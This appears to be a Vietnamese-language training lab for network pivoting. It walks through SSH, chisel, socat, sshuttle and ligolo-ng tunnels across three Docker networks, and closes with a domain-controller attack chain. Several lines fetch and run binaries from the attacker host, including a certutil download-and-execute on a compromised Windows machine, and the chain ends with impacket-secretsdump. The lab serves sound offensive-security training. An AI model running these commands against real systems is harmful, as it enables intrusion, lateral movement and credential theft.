# Lab Port-Forwarding & Tunneling

## Topology

```
[attacker]──net1──[pivot1]──net2──[pivot2]──net3──[target:8080]
10.10.1.10        10.10.1.20      10.10.2.20       10.10.3.20
                  10.10.2.10      10.10.3.10
```

**Rules:**
- attacker thấy pivot1 qua net1 (10.10.1.x)
- pivot1 thấy pivot2 qua net2 (10.10.2.x)
- pivot2 thấy target qua net3 (10.10.3.x)
- attacker **KHÔNG** trực tiếp thấy pivot2 hay target

## Credentials

| Host | IP (kề attacker) | SSH Password |
|------|------------------|--------------|
| pivot1 | 10.10.1.20 | pivot1pass |
| pivot2 | 10.10.2.20 | pivot2pass |
| target | 10.10.3.20 | no SSH — Flask only |

---

## Khởi động lab

```bash
docker compose up -d --build
docker compose ps
```

Vào attacker:
```bash
docker exec -it attacker bash
```

Kiểm tra connectivity ban đầu từ attacker:
```bash
ping 10.10.1.20   # pivot1 — OK
ping 10.10.2.20   # pivot2 — FAIL (không thấy)
ping 10.10.3.20   # target — FAIL (không thấy)
curl 10.10.3.20:8080  # FAIL
```

**Lưu ý chung:**
- Lần đầu `ssh` tới mỗi host sẽ hỏi xác nhận fingerprint → gõ `yes`
- `ssh -f` hỏi password **trước** khi chạy nền — gõ password bình thường
- Nếu lệnh báo `Address already in use` → port đã có tunnel cũ, kill nó trước (xem Debug Tips)
- Cuối mỗi bài có mục **Dọn dẹp** — chạy xong để về trạng thái sạch, các bài độc lập nhau, làm theo thứ tự nào cũng được

---

## Bài 1 — SSH Local Port Forward (1 hop)

**Mục tiêu:** Truy cập web trên net2 (pivot2:8080) và web local-only trên pivot1, từ attacker qua pivot1.

```
attacker:9001 → [SSH tunnel qua pivot1] → pivot2:8080 (net2)
attacker:9005 → [SSH tunnel qua pivot1] → 127.0.0.1:8080 (Flask local của pivot1)
```

```bash
# Trên attacker
ssh -L 9001:10.10.2.20:8080 root@10.10.1.20 -N -f
# Password: pivot1pass

curl http://127.0.0.1:9001          # → "Web 02 pivot2"
```

Bonus — Flask trên pivot1 bind `127.0.0.1:8080` (không truy cập được từ ngoài):

```bash
ssh -L 9005:127.0.0.1:8080 root@10.10.1.20 -N -f
curl http://127.0.0.1:9005          # → "Local Web 01"
```

**Giải thích:**
- `-L 9001:10.10.2.20:8080` → bind local port 9001, forward đến 10.10.2.20:8080 qua pivot1
- pivot1 có route đến net2 nên nó kết nối được pivot2
- **Lưu ý:** pivot1 **KHÔNG** có route đến net3 (10.10.3.x) — không thể forward thẳng đến target bằng 1 hop, phải đi qua pivot2 (xem Bài 3)
- `-L 9005:127.0.0.1:8080` → đọc Flask "Local Web 01" trên pivot1 — service chỉ nghe loopback nên SSH forward là cách duy nhất truy cập từ ngoài

**Dọn dẹp** (trên attacker — kill mọi ssh tunnel đã mở):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
```

---

## Bài 2 — SSH Dynamic SOCKS5 (1 hop)

**Mục tiêu:** SOCKS5 proxy qua pivot1, dùng proxychains truy cập net2.

```bash
# Trên attacker
ssh -D 1080 root@10.10.1.20 -N -f
# Password: pivot1pass

# SOCKS của pivot1 chỉ thấy net1 + net2 → test với pivot2
proxychains4 curl http://10.10.2.20:8080      # → "Web 02 pivot2"

# Có thể dùng curl --socks5
curl --socks5 127.0.0.1:1080 http://10.10.2.20:8080
```

**Lưu ý:** SOCKS qua pivot1 **KHÔNG** tới được net3 (10.10.3.x) vì pivot1 không có route — muốn tới target phải chain SOCKS 2 lớp (xem Bài 3 cách C).

**Dọn dẹp** (trên attacker):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
```

---

## Bài 3 — Double SSH Tunnel (2 hop)

**Mục tiêu:** Từ attacker, tunnel qua pivot1 → pivot2 → target.

**Lưu ý:** 3 cách dưới là các phương án thay thế — giữa các lần thử chạy block **Dọn dẹp** ở cuối bài để kill tunnel cũ, nếu không sẽ báo `Address already in use`.

### Cách A: Local forward chained

```bash
# Bước 1: forward attacker:2222 → pivot2:22 (qua pivot1)
ssh -L 2222:10.10.2.20:22 root@10.10.1.20 -N -f
# Password: pivot1pass

# Bước 2: forward attacker:9002 → target:8080 (qua pivot2, qua tunnel bước 1)
# root@127.0.0.1 -p 2222 = SSH vào pivot2 qua tunnel
ssh -L 9002:10.10.3.20:8080 root@127.0.0.1 -p 2222 -N -f
# Password: pivot2pass

# Access
curl http://127.0.0.1:9002/flag
```

### Cách B: ProxyJump

```bash
ssh -J root@10.10.1.20 root@10.10.2.20 -L 9002:10.10.3.20:8080 -N -f
# Hỏi lần lượt password pivot1 (pivot1pass) rồi pivot2 (pivot2pass)
curl http://127.0.0.1:9002/flag
```

### Cách C: Dynamic SOCKS chain

```bash
# SOCKS qua pivot1
ssh -D 1080 root@10.10.1.20 -N -f

# SSH qua SOCKS vào pivot2, mở SOCKS thứ 2 trên port 1081
proxychains4 ssh -D 1081 root@10.10.2.20 -N -f
# sửa /etc/proxychains4.conf: socks5 127.0.0.1 1081

proxychains4 curl http://10.10.3.20:8080/flag
```

**Dọn dẹp** (trên attacker — kill mọi tunnel ssh + trả proxychains về SOCKS 1080):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
sed -i 's/1081/1080/' /etc/proxychains4.conf
```

---

## Bài 4 — Chisel Reverse Tunnel

**Mục tiêu:** Không dùng SSH, dùng Chisel tạo reverse tunnel đến target.

```
target:8080 ←[pivot2 client]← pivot1:9003 ←[pivot1 client]← attacker:9003
```

**Lưu ý:** 1 client chisel trên pivot1 `R:9003:10.10.3.20:8080` sẽ FAIL vì pivot1
không có route đến net3 — phải chain 2 hop chisel qua pivot2.

```bash
# === Trên attacker: chisel server + phục vụ binary ===
chisel server -p 8888 --reverse &
cd /usr/local/bin && python3 -m http.server 9999 &   # serve chisel binary

# === Trên pivot1 (docker exec -it pivot1 bash) ===
wget http://10.10.1.10:9999/chisel -O /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel server -p 9999 --reverse &                # server hop-2, thấy được qua net2
python3 -m http.server 8000 --directory /tmp &        # relay binary cho pivot2
/tmp/chisel client 10.10.1.10:8888 R:9003:127.0.0.1:9003 &
# → attacker:9003 forward về pivot1:9003

# === Trên pivot2 (docker exec -it pivot2 bash) ===
wget http://10.10.2.10:8000/chisel -O /tmp/chisel && chmod +x /tmp/chisel
# (pivot2 không thấy attacker:9999 — lấy binary từ http server của pivot1 trên net2)
/tmp/chisel client 10.10.2.10:9999 R:9003:10.10.3.20:8080 &
# → pivot1:9003 forward đến target:8080

# === Trên attacker ===
curl http://127.0.0.1:9003/flag
```

**Giải thích:**
- `R:` = reverse forward — bind port phía **server**, kết nối được dial từ phía **client**
- Hop 1: client trên pivot2 reverse-expose `target:8080` về `pivot1:9003` (qua net2)
- Hop 2: client trên pivot1 reverse-expose `127.0.0.1:9003` của chính nó về `attacker:9003` (qua net1)
- Kết quả: `attacker:9003 → pivot1:9003 → target:8080` — 2 tầng chisel, không đụng SSH

**Dọn dẹp:**
```bash
# attacker — kill chisel server + http.server phục vụ binary
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
kill $(ss -tlnpH "sport = 9999" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null

# pivot1 — kill chisel server+client + http.server relay
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null

# pivot2 — kill chisel client
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
```

---

## Bài 5 — Chisel `R:socks` (Reverse SOCKS động)

**Mục tiêu:** Chisel không chỉ forward từng port — `R:socks` mở SOCKS5 **động** trên phía server, mọi đích TCP mà phía client nhìn thấy đều đi qua được, không cần chỉ định trước.

```
attacker ──[SOCKS 127.0.0.1:1080]←─ R:socks ←─ pivot1 (thấy net1+net2)
pivot1:1080 ──[SOCKS 0.0.0.0:1080]←─ R:socks ←─ pivot2 (thấy net2+net3)
```

### Phần 1: `R:socks` — SOCKS trên attacker, nhìn được mạng của pivot1

```bash
# === Trên attacker: chisel server + phục vụ binary ===
chisel server -p 8888 --reverse &
cd /usr/local/bin && python3 -m http.server 9999 &

# === Trên pivot1 (docker exec -it pivot1 bash) ===
wget http://10.10.1.10:9999/chisel -O /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel client 10.10.1.10:8888 R:socks &
# → SOCKS5 lắng nghe ở attacker:127.0.0.1:1080, egress = mạng pivot1 thấy

# === Trên attacker — đích nào trong net1+net2 cũng được, không cần mở port ===
curl --socks5 127.0.0.1:1080 http://10.10.2.20:8080      # → "Web 02 pivot2"
proxychains4 curl http://10.10.2.20:8080               # → giống hệt ssh -D
```

### Phần 2: `R:0.0.0.0:socks` — share SOCKS cho cả mạng

```bash
# === Trên pivot1: server hop-2 + relay binary cho pivot2 ===
/tmp/chisel server -p 9999 --reverse &
python3 -m http.server 8000 --directory /tmp &

# === Trên pivot2 (docker exec -it pivot2 bash) ===
wget http://10.10.2.10:8000/chisel -O /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel client 10.10.2.10:9999 "R:0.0.0.0:socks" &
# → SOCKS5 lắng nghe ở pivot1 TRÊN MỌI interface (:1080), egress = mạng pivot2 thấy

# === Trên attacker — gọi thẳng SOCKS của pivot1 → toàn bộ net3 ===
curl --socks5 10.10.1.20:1080 http://10.10.3.20:8080/flag   # → FLAG{...}
curl --socks5 10.10.1.20:1080 http://10.10.2.20:8080      # → "Web 02 pivot2"
```

**Giải thích:**
- `R:socks` mặc định bind `127.0.0.1:1080` **phía server** — chỉ máy chạy server dùng được. Thêm `0.0.0.0:` để bind ra interface → máy khác trong mạng dùng chung (như `ssh -R` + `GatewayPorts`).
- Đây là "cổng SOCKS ngược": client pivot **dial ra** tới server, không cần SSH, không cần cred, không cần mở port inbound trên pivot — kịch bản "có RCE/shell nhưng không có SSH access" dùng đúng cái này.
- SOCKS5 vẫn là **tầng 4**: chỉ TCP, tool lạ phải qua `--socks5`/proxychains — muốn full-IP (`ping`, UDP) thì dùng ligolo-ng (Bài 9).

**Dọn dẹp:**
```bash
# attacker — kill chisel + http.server
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
kill $(ss -tlnpH "sport = 9999" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null

# pivot1 — kill chisel + http.server
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null

# pivot2 — kill chisel
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "chisel" ] && kill $p; done
```

---

## Bài 6 — socat Relay

**Mục tiêu:** Dùng socat làm relay không cần SSH.

```bash
# Trên pivot2 (docker exec -it pivot2 bash)
socat TCP-LISTEN:8888,fork,reuseaddr TCP:10.10.3.20:8080

# Trên pivot1 (docker exec -it pivot1 bash)
socat TCP-LISTEN:7777,fork,reuseaddr TCP:10.10.2.20:8888

# Trên attacker
curl http://10.10.1.20:7777/flag
```

Mỗi `socat` chạy foreground ở terminal của pivot tương ứng — mở 2 cửa sổ `docker exec`, hoặc thêm `&` để chạy nền.

**Chain:** attacker → pivot1:7777 → pivot2:8888 → target:8080

**Dọn dẹp** (Ctrl+C nếu socat đang foreground, hoặc trên pivot1 và pivot2):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "socat" ] && kill $p; done
```

---

## Bài 7 — sshuttle (VPN-over-SSH)

**Mục tiêu:** Route toàn bộ net3 traffic qua SSH, không cần proxychains.

```bash
# Trên attacker — lớp 1: route net2 qua pivot1
sshuttle -r root@10.10.1.20 10.10.2.0/24 --ssh-cmd "ssh -o StrictHostKeyChecking=no"
# Password: pivot1pass — chạy foreground, mở shell khác cho lớp 2 (hoặc thêm &)

# Lớp 2: route net3 qua pivot2 — giờ pivot2 đã reachable qua tunnel lớp 1
sshuttle -r root@10.10.2.20 10.10.3.0/24 --ssh-cmd "ssh -o StrictHostKeyChecking=no"
# Password: pivot2pass

# Giờ truy cập trực tiếp không cần proxy
curl http://10.10.3.20:8080/flag
nc -zv 10.10.3.20 8080
```

**Lưu ý:**
- Route `10.10.3.0/24` qua pivot1 là vô nghĩa — pivot1 không thấy net3. Phải sshuttle lồng: lớp 1 mở đường tới pivot2, lớp 2 mới route được net3.
- sshuttle chỉ tunnel **TCP/UDP** — `ping` (ICMP) **không** đi qua tunnel, ping sẽ vẫn fail. Test bằng `curl`/`nc`.

**Dọn dẹp** (trên attacker — kill sshuttle, nó tự gỡ iptables rules khi thoát):
```bash
for f in /proc/[0-9]*/cmdline; do p=${f#/proc/}; p=${p%/cmdline}; [ "$p" != "$$" ] && tr '\0' ' ' <$f 2>/dev/null | grep -q sshuttle && kill $p; done
```

---

## Bài 8 — SSH Reverse Forward (`-R`)

**Mục tiêu:** Chiều ngược của `-L` — đẩy dịch vụ trên attacker ra ngoài qua pivot. 2 ứng dụng: pivot kéo dịch vụ/payload từ attacker, và pivot được SOCKS thoát ra Internet qua attacker.

```
attacker:8000 (web) → [SSH -R qua pivot1] → pivot1:8899 (mọi host trên net1+net2 truy cập được)
pivot1:1080 (SOCKS) → traffic đi ngược qua tunnel → thoát ra qua attacker
```

### Phần 1: Expose dịch vụ attacker cho cả mạng nội bộ

```bash
# Trên attacker — dựng web server nội bộ
python3 -m http.server 8000 &

# SSH -R: bind port 8899 TRÊN pivot1, forward ngược về attacker:8000
ssh -R 8899:127.0.0.1:8000 root@10.10.1.20 -N -f
# Password: pivot1pass

# Từ pivot2 (docker exec -it pivot2 bash) — truy cập dịch vụ của attacker
# qua IP net2 của pivot1 (pivot2 không thấy net1!):
curl http://10.10.2.10:8899    # → directory listing của attacker
```

### Phần 2: Reverse dynamic SOCKS — pivot1 thoát ra qua attacker

```bash
# Trên attacker — -R 1080 không chỉ định đích → SOCKS server trên pivot1
ssh -R 1080 root@10.10.1.20 -N -f

# Trên pivot1 — mọi traffic qua SOCKS đi ngược tunnel, thoát ra từ attacker
curl --socks5 127.0.0.1:1080 https://ifconfig.me
# → IP public của attacker (NAT docker), KHÔNG phải IP của pivot1
```

**Giải thích:**
- `-R 8899:127.0.0.1:8000` → sshd trên pivot1 listen `0.0.0.0:8899` (nhờ `GatewayPorts yes` trong sshd_config — mặc định `no` chỉ bind 127.0.0.1), kết nối tới nó được forward ngược tunnel về `attacker:8000`
- `-R 1080` (không có đích) → dynamic SOCKS trên pivot1, egress qua attacker — mô phỏng kịch bản pivot không có Internet nhưng attacker có
- Đây là chiều đi của payload/exfil trong thực tế: `-L` kéo vào, `-R` đẩy ra

**Dọn dẹp** (trên attacker — kill ssh + http.server):
```bash
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null
```

---

## Bài 9 — Ligolo-ng (pivot qua TUN interface)

**Mục tiêu:** Dùng ligolo-ng — tool pivoting hiện đại (chuẩn mới thay sshuttle trong OSCP). `proxy` chạy trên máy mình, `agent` chạy trên host bị chiếm; traffic vào **TUN interface** được đẩy xuống agent rồi đi tiếp bằng chính routing của host đó. Stack nhiều agent = pivot nhiều hop.

```
attacker(ligolo-proxy :11601) ←─agent─ pivot1(ligolo-proxy :11601) ←─agent─ pivot2 → target
         tun "ligolo"                           tun "ligolo"
```

Binary `proxy` và `agent` (ligolo-ng) đã có sẵn trong `/usr/local/bin` của attacker — phát tán xuống pivots bằng `http.server` như Bài 4.

### Hop 1: proxy trên attacker + agent trên pivot1 → vào net2

```bash
# === attacker terminal 1 — chạy proxy, GIỮ console này mở ===
proxy -selfcert -laddr 0.0.0.0:11601

# === attacker terminal 2 (docker exec -it attacker bash mới) — phát binary ===
cd /usr/local/bin && python3 -m http.server 8000 &

# === pivot1 (docker exec -it pivot1 bash) ===
curl -s http://10.10.1.10:8000/agent -o /tmp/agent
chmod +x /tmp/agent
nohup /tmp/agent -connect 10.10.1.10:11601 -ignore-cert &
# quay lại terminal 1 attacker thấy: "Agent joined. name=root@pivot1"

# === trong console ligolo của attacker (terminal 1) ===
ligolo-ng » interface_create --name ligolo
ligolo-ng » session
#   ? Specify a session → Enter (chọn agent root@pivot1)
[Agent : root@pivot1] » tunnel_start --tun ligolo
#   → "Starting tunnel to root@pivot1"

# === attacker terminal 2 — route net2 vào TUN rồi test ===
ip route add 10.10.2.0/24 dev ligolo
curl http://10.10.2.20:8080          # → "Web 02 pivot2"
ping -c2 10.10.2.20                  # → OK (ligolo cũng mang được ICMP)
```

### Hop 2: proxy thứ 2 trên pivot1 + agent trên pivot2 → vào net3

```bash
# === pivot1 — tải proxy từ attacker, chạy console thứ 2 (GIỮ mở) ===
curl -s http://10.10.1.10:8000/proxy -o /tmp/proxy
chmod +x /tmp/proxy
/tmp/proxy -selfcert -laddr 0.0.0.0:11601

# === pivot1, terminal khác (docker exec -it pivot1 bash) — relay binary cho pivot2 ===
python3 -m http.server 8000 --directory /tmp &

# === pivot2 (docker exec -it pivot2 bash) ===
curl -s http://10.10.2.10:8000/agent -o /tmp/agent
chmod +x /tmp/agent
nohup /tmp/agent -connect 10.10.2.10:11601 -ignore-cert &

# === console ligolo TRÊN PIVOT1 ===
ligolo-ng » interface_create --name ligolo
ligolo-ng » session                  # Enter chọn agent root@pivot2
[Agent : root@pivot2] » tunnel_start --tun ligolo

# === pivot1, terminal khác — route net3 vào tun CỦA pivot1 ===
ip route add 10.10.3.0/24 dev ligolo

# === attacker — route net3 vào tun của attacker ===
ip route add 10.10.3.0/24 dev ligolo
curl http://10.10.3.20:8080/flag     # → FLAG{...}
ping -c2 10.10.3.20                  # → OK
```

**Giải thích:**
- Agent không cần root, proxy chỉ cần listen — mô hình "implant gọi về C2".
- Đường đi của gói tin tới net3: attacker → tun → agent-pivot1 → stack mạng của pivot1 (route `10.10.3.0/24 dev ligolo`) → tun-pivot1 → agent-pivot2 → target. **Mỗi hop cần route trên máy đó**.
- `interface_create` tạo TUN ngay trong console (cần `/dev/net/tun` — compose đã map sẵn cho attacker và pivot1). Nếu lỗi, tạo tay: `ip tuntap add dev ligolo mode tun && ip link set ligolo up`.
- Console trên mỗi proxy chỉ quản agent kết nối **trực tiếp** vào nó — muốn hop tiếp, dựng proxy mới trên pivot đó.

**Dọn dẹp** (Ctrl+C trong các console ligolo đang foreground, hoặc kill như dưới):
```bash
# attacker
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "proxy" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null
ip link del ligolo 2>/dev/null; rm -f ligolo-ng.yaml

# pivot1 — kill agent + proxy + http.server relay + tun
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; n=$(cat $f 2>/dev/null); [ "$n" = "agent" -o "$n" = "proxy" ] && kill $p; done
kill $(ss -tlnpH "sport = 8000" | grep -oP 'pid=\K[0-9]+' | head -1) 2>/dev/null
ip link del ligolo 2>/dev/null; rm -f ligolo-ng.yaml

# pivot2 — kill agent
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "agent" ] && kill $p; done
```

---

## Debug Tips

```bash
# attacker không có ps/pgrep (image slim, thiếu procps) — dùng ss + /proc
# Xem port đang listen kèm pid process
ss -tlnp

# Kill tunnel theo port (ví dụ 9001)
kill $(ss -tlnpH "sport = 9001" | grep -oP 'pid=\K[0-9]+' | head -1)

# Xem routing table
ip route show

# Test kết nối đến port
nc -zv 10.10.1.20 22
nc -zv 10.10.3.20 8080

# Kill process theo tên (ssh / chisel / socat — attacker không có pkill)
for f in /proc/[0-9]*/comm; do p=${f#/proc/}; p=${p%/comm}; [ "$(cat $f 2>/dev/null)" = "ssh" ] && kill $p; done

# Cách reset mạnh nhất — restart container từ máy host (Windows):
docker restart attacker pivot1 pivot2
# Mọi tunnel/process chết sạch, sshd + Flask tự khởi động lại
```

---

## Chọn tool theo tình huống

Không phải lúc nào cũng cần thông cả 3 mạng, và không phải lúc nào pivot cũng có SSH. Bảng này tóm tắt khi nào dùng gì — cột "Bài" trỏ tới bài lab có lệnh mẫu tương ứng.

### Theo điều kiện pivot

| Bạn có gì trên pivot | Dùng | Bài | Vì sao |
|---|---|---|---|
| SSH cred (`user:pass` hoặc key) | `ssh -L` / `-D` / `-J` | 1, 2, 3 | Không cần cài gì lên pivot — sshd có sẵn |
| Chỉ có shell/RCE, **không có SSH** | chisel `client ... R:socks`, ligolo `agent -connect` | 4, 5, 9 | Agent **dial ra** tới server trên máy mình — không cần cred, không cần mở port inbound trên pivot |
| Pivot không tải được binary từ attacker | Relay `python3 -m http.server` qua từng hop | 4, 5, 9 | Mỗi pivot chỉ thấy mạng kề — đẩy binary nhích dần |
| Pivot chỉ có `nc`/`socat`, không cài được gì | socat relay chain | 6 | Zero-dependency, đổi lại phải mở port từng tầng |
| Pivot là **Windows** | `chisel.exe` / `ligolo-agent.exe` | 5, 9 | Cả 2 đều single-binary, agent không cần admin |
| Pivot Linux không cho phép cài TUN/admin | `ssh -D`, chisel `R:socks` | 2, 5 | SOCKS chỉ cần quyền user thường |
| Firewall chỉ cho HTTP/HTTPS ra ngoài | chisel (transport = websocket/HTTP) | 4, 5 | Tunnel bên trong HTTP — qua được cả proxy công ty |

### Theo nhu cầu

| Nhu cầu | Dùng | Bài |
|---|---|---|
| Forward đúng 1 port, 1 đích (web, SSH vào target) | `ssh -L` | 1 |
| Nhiều đích linh hoạt trong 1-2 subnet, TCP | `ssh -D` hoặc chisel `R:socks` | 2, 5 |
| Đích net3+ cần vượt 2 pivot cùng có SSH | `ssh -J` hoặc chain `-L`/SOCKS | 3 |
| Tool cần route như VPN nhưng không cài được TUN | sshuttle | 7 |
| Cần **ICMP/UDP** (ping, DNS, `nmap -sS`), nhiều tool lạ | **ligolo-ng** — duy nhất mang IP nguyên vẹn | 9 |
| Đẩy dịch vụ/payload từ attacker **ra** mạng nội bộ (chiều ngược) | `ssh -R` hoặc chisel `R:socks` bind `0.0.0.0` | 8, 5 |
| Tool bên thứ 3 trên mạng cần dùng chung tunnel | chisel `R:0.0.0.0:socks` (share SOCKS ra interface) | 5 |
| Egress cho pivot không có Internet | `ssh -R 1080` (reverse SOCKS) | 8 |

### Chuỗi kinh điển: `kali → pivot1 (ubuntu) → pivot2 (windows) → target (DC Windows)`

Thực tế thi/đánh **không ai dựng sẵn 2 hop** — luôn là pivot từng tầng: foothold một máy, recon phát hiện subnet mới, rồi mới nghĩ tới pivot tiếp. Quy trình tối ưu theo đúng trình tự đó (map 1-1 với topology lab; pivot2 của lab là Linux nhưng flow với Windows y hệt — chỉ đổi binary và cách upload):

**Pha 1 — Foothold pivot1 (đã có SSH cred): ligolo ngay từ đầu**

Bài toán AD chắc chắn sẽ cần pivot sâu + UDP (DNS/Kerberos) nên ligolo là lựa chọn tối ưu duy nhất — SSH cred chỉ dùng làm đường **upload agent miễn phí**, không phải tunnel:

```bash
# Trên kali — agent/proxy để sẵn ở ~ và đã cd ~ từ trước:
./proxy -selfcert -laddr 0.0.0.0:11601              # console, GIỮ mở

# Đẩy agent qua chính SSH rồi cho nó dial về kali:
scp agent root@10.10.1.20:/tmp/
ssh root@10.10.1.20 "chmod +x /tmp/agent && nohup /tmp/agent -connect <kali>:11601 -ignore-cert &"

# Trong console ligolo: session → tunnel_start --tun ligolo
# Trên kali:
ip route add 10.10.2.0/24 dev ligolo
```

**Pha 2 — Recon từ pivot1: phát hiện pivot2 Windows**

Qua TUN của ligolo, tool chạy **trực tiếp** — không proxychains, không ép `-sT`:

```bash
# Trên kali:
nmap -Pn -p22,80,135,139,445,3389,5985 10.10.2.20
# Windows: 445/3389/5985 open — KHÔNG có port 22 → ssh -J chết ngay đây
```

**Pha 3 — RCE trên pivot2 → giờ mới dựng pivot thứ 2**

Windows không có sshd, chỉ có shell/WinRM → agent phải **dial-out về proxy trên máy kề nó** (pivot2 không có route về kali):

```bash
# Trên pivot1 — kéo cả proxy (cho mình) và agent.exe (cho pivot2) từ ~ trên kali:
scp user@<kali>:~/proxy /tmp/ && chmod +x /tmp/proxy
scp user@<kali>:~/agent.exe /tmp/
/tmp/proxy -selfcert -laddr 0.0.0.0:11601
python3 -m http.server 8000 --directory /tmp &     # serve agent.exe sang net2

# Trên pivot2 (Windows, qua shell/RCE) — certutil/iwr có sẵn, zero dependency:
certutil -urlcache -f http://10.10.2.10:8000/agent.exe C:\Windows\Temp\a.exe
C:\Windows\Temp\a.exe -connect 10.10.2.10:11601 -ignore-cert
# (agent không cần quyền admin)
```

**Pha 4 — Stack route → tool AD chạy thẳng vào DC**

```bash
# Console ligolo trên pivot1: session → tunnel_start --tun ligolo
ip route add 10.10.3.0/24 dev ligolo        # trên pivot1
ip route add 10.10.3.0/24 dev ligolo        # trên kali

# Giờ kali như ngồi trong mạng AD — không cần proxychains:
bloodhound-python -d corp.local -ns 10.10.3.20 -c All --zip
impacket-secretsdump corp.local/administrator@10.10.3.20
```

**Điểm mấu chốt:**

- Chọn **ligolo ngay từ Pha 1** vì đã biết phải đi sâu: một toolchain xuyên suốt — proxy stack lên nhau theo hop, không phải vừa SOCKS vừa TUN vừa proxychains lẫn lộn. SSH cred chỉ là đường phát binary, không phải tunnel.
- Agent luôn `-connect` về proxy trên máy **kề nó** (`pivot2 → 10.10.2.10:11601`), không bao giờ về kali — máy bị chiếm không có route ngược ra ngoài.
- Nếu bài chỉ cần TCP (impacket đều TCP) và muốn rẻ hơn → `chisel.exe client 10.10.2.10:9999 "R:0.0.0.0:socks"` thay Pha 3, kali proxychains thẳng tới SOCKS trên pivot1. Nhưng enum AD cần DNS/LDAP/Kerberos UDP — ligolo "khỏe" hơn hẳn qua SOCKS.

### Quy tắc chọn nhanh

1. **Có SSH?** → dùng SSH (`-L` cho 1 đích, `-D` cho nhiều đích, `-J` cho nhiều hop, `-R` cho chiều ngược). Zero-install là vua.
2. **Không có SSH nhưng chạy được binary?** → chisel (`R:socks`) cho TCP, ligolo cho full-IP.
3. **Không chạy được gì?** → relay bằng đồ có sẵn (socat/nc) hoặc SSH port-forward vòng qua.
4. **Cần >TCP?** → chỉ có ligolo-ng (hoặc routing thật nếu được quyền admin trên pivot).

## Dọn lab

```bash
docker compose down
```
